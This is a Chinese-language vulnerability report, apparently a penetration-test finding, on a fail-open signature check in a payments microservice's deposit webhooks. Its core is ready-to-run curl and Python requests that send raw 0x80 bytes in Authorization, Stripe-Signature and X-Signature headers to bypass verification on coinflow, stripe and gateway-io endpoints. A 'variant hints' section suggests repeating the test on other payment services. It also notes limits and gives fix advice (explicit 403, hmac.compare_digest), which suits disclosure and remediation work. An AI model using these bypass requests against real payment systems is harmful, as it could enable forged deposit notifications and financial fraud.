# mt-payments 存款 webhook 验签 fail-open（签名头含非 ASCII 字节）

## 一句话
支付微服务的存款类 webhook（`/api/v1/webhooks/{coinflow,stripe,gateway-io}/`）在验签头里
只要出现 **1 个 0x80–0xFF 的非 ASCII 原始字节**，验签结果就从
`403 {"error":"verification_failed"}` 翻转成 `200 {"status":"ok"}`。
0x7F（DEL）、纯 ASCII、空值仍然 403 → 不是"头缺失即放行"，而是编码/比较异常被吞后 fail-open。

与同主机另一条（`/api/v1/webhooks/integration/` 干脆不校验调用方）是两个独立缺陷：
本条针对的正是那条里拿来当"别处确实有验签"对照的 coinflow 端点。

## 前置条件
- 能匿名访问支付微服务 HTTPS（无需账号 / Cookie / API key / 真实签名）
- 执行机有系统代理时必须 `curl --noproxy '*'`、requests 用 `trust_env=False`，否则代理页会伪造 200
- 必须发送**原始高位字节**；经 URL 编码（`%80`）或 JSON 转义后失效

## 复现（curl）

```bash
P='https://<PAYMENTS_HOST>'

# 0) 阴性对照：ASCII 伪造签名 → 403
curl -sS --noproxy '*' -i -X POST "$P/api/v1/webhooks/coinflow/" \
  -H 'Content-Type: application/json' \
  -H "Authorization: $(printf 'A%.0s' {1..64})" -d '{}'
# HTTP/1.1 403 Forbidden
# {"error": "verification_failed"}

# 1) 命中：1 字节 0x80 即可
curl -sS --noproxy '*' -i -X POST "$P/api/v1/webhooks/coinflow/" \
  -H 'Content-Type: application/json' \
  -H $'Authorization: \x80\x80\x80\x80' -d '{}'
# HTTP/1.1 200 OK   Content-Length: 16
# {"status": "ok"}

# 2) stripe 存款 webhook（同一缺陷）
curl -sS --noproxy '*' -i -X POST "$P/api/v1/webhooks/stripe/" \
  -H 'Content-Type: application/json' \
  -H $'Stripe-Signature: t=1700000000,v1=\x80\x80\x80\x80' -d '{}'
# 同头 v1=deadbeef（ASCII）→ 403；v1 含 0x80 → 200 {"status":"ok"}

# 3) gateway-io webhook（同一缺陷）
curl -sS --noproxy '*' -i -X POST "$P/api/v1/webhooks/gateway-io/" \
  -H 'Content-Type: application/json' \
  -H $'X-Signature: \x80\x80\x80\x80' -H 'X-Timestamp: 1700000000' -d '{}'
# ASCII X-Signature → 403；含 0x80 → 200

# 4) 阴性边界：出款类 webhook 对同输入 fail-closed，不要误算
#    POST /api/v1/webhooks/stripe-payouts/   (Stripe-Signature 非 ASCII)
#    POST /api/v1/webhooks/fireblocks/       (Fireblocks-Signature / Authorization / X-Signature 非 ASCII)
#    → 仍 403 {"error":"verification_failed"}
```

python requests 版本要点：

```python
s = requests.Session(); s.trust_env = False          # 关键：不吃系统代理
r = s.post(f"{P}/api/v1/webhooks/coinflow/",
           data=b"{}",
           headers={b"Content-Type": b"application/json",
                    b"Authorization": b"\x80\x80\x80\x80"})
# r.status_code == 200, r.text == '{"status": "ok"}'
```

## 判据表

| 输入 | 观察 | 结论 |
|---|---|---|
| Authorization 64×ASCII / 空 / 0x7F | 403 `verification_failed` | 验签闸门在位 |
| 签名头含任一 0x80–0xFF | 200 `{"status":"ok"}` | fail-open 绕过成立 |
| 端口/路径打错 | 404 / Django technical 404 | 换 `--resolve` 直连源站重试 |
| 走了系统代理 | 9B/5xx 或莫名 200 页面 | 加 `--noproxy '*'` |

## 已知边界（别过度声称）

1. **无差别 ACK**：fail-open 分支对任意畸形体返同一响应 ——
   `Content-Type: text/plain` + `hello` 不触发 415，`not-json` 不触发 400，
   仍然 200 `{"status":"ok"}`。而同服务 `webhooks/integration/` 会对 `not-json` 返
   `400 {"error":"parse_error"}`、对 `{}` 返 `{"status":"ok","skipped":"no external_id"}`。
   → 说明该 200 很可能是"异常吞掉后直接 ACK"，**没有进入事件解析/入账逻辑**。
2. **200 是视图层的**：服务端 `/metrics` 里
   `django_http_responses_total_by_status_view_method_total{method="POST",status="200",view="webhook-coinflow"}` 计数随请求增长，
   同 view 另有 403 计数 → 不是代理/CDN 伪造的 200。
3. **资金链未闭环**：本轮未观察到任何交易记录、余额或入账副作用，
   "伪造充值 → 入账（mint）"未被证实。要坐实需读 mt-payments 源码
   （`apps/webhooks/*` 的验签实现与 ACK 后的 return 位置）或 DB 读权，看是否
   存在"验签函数返回 True/异常被宽 except 捕获后直接 return 200"且后续确实调用入账服务。
4. 修法方向：签名头先 `bytes` 解码失败应显式 `return 403`，不要在宽 `except` 里放行；
   比较用 `hmac.compare_digest` 且全程保持 bytes。

## 变体提示（同类目标可平移）
- 任何自研支付微服务的 `Authorization` / `*-Signature` 头都可做这个 3 值测试：
  `ASCII 伪值` / `0x7F` / `0x80`。差异出现即大概率是编码异常被吞。
- 顺带测 `0xC0`、`0xFF` 与多字节 UTF-8 序列（如 `\xC3\x28`），覆盖"解码后校验"路径。
